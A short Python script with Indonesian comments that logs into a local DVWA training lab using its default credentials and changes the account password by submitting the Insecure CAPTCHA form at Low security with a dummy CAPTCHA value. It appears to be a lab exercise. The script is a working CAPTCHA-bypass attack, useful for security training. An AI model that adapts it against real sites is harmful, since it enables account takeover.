import requests
from bs4 import BeautifulSoup

# -------------------- Konfigurasi --------------------
BASE_URL = "http://localhost/DVWA"
USERNAME = "admin"        # ganti sesuai DVWA-mu
PASSWORD = "password"     # ganti sesuai DVWA-mu
NEW_PASSWORD = "newpass123"
# -----------------------------------------------------

sess = requests.Session()

def login_dvwa():
    """Login ke DVWA dan ambil token CSRF"""
    print("[*] Mengambil halaman login DVWA...")
    r = sess.get(f"{BASE_URL}/login.php")
    soup = BeautifulSoup(r.text, "html.parser")
    token_tag = soup.find("input", {"name": "user_token"})
    if not token_tag:
        print("[-] Token login tidak ditemukan.")
        return False
    token = token_tag.get("value", "")
    print(f"[*] Token login: {token}")

    login_data = {
        "username": USERNAME,
        "password": PASSWORD,
        "Login": "Login",
        "user_token": token
    }

    r = sess.post(f"{BASE_URL}/login.php", data=login_data)
    if "logout.php" in r.text:
        print("[+] Login berhasil.")
        return True
    else:
        print("[-] Login gagal.")
        return False

def change_password():
    """Submit form ganti password tanpa perlu CAPTCHA (Low Security)"""
    print("[*] Mengambil halaman Insecure CAPTCHA untuk token CSRF...")
    r = sess.get(f"{BASE_URL}/vulnerabilities/captcha/")
    soup = BeautifulSoup(r.text, "html.parser")
    token_tag = soup.find("input", {"name": "user_token"})
    token = token_tag.get("value", "") if token_tag else ""

    form_data = {
        "step": "1",
        "password_new": NEW_PASSWORD,
        "password_conf": NEW_PASSWORD,
        "captcha_code": "bypass",   # Di Level Low, DVWA tidak validasi CAPTCHA
        "Change": "Change",
        "user_token": token
    }

    r = sess.post(f"{BASE_URL}/vulnerabilities/captcha/", data=form_data)
    if "Password Changed" in r.text or "successfully" in r.text:
        print("[+] Password berhasil diganti.")
    else:
        print("[-] Gagal mengganti password. Cek token atau halaman.")

# -------------------- Main --------------------
if __name__ == "__main__":
    if login_dvwa():
        change_password()
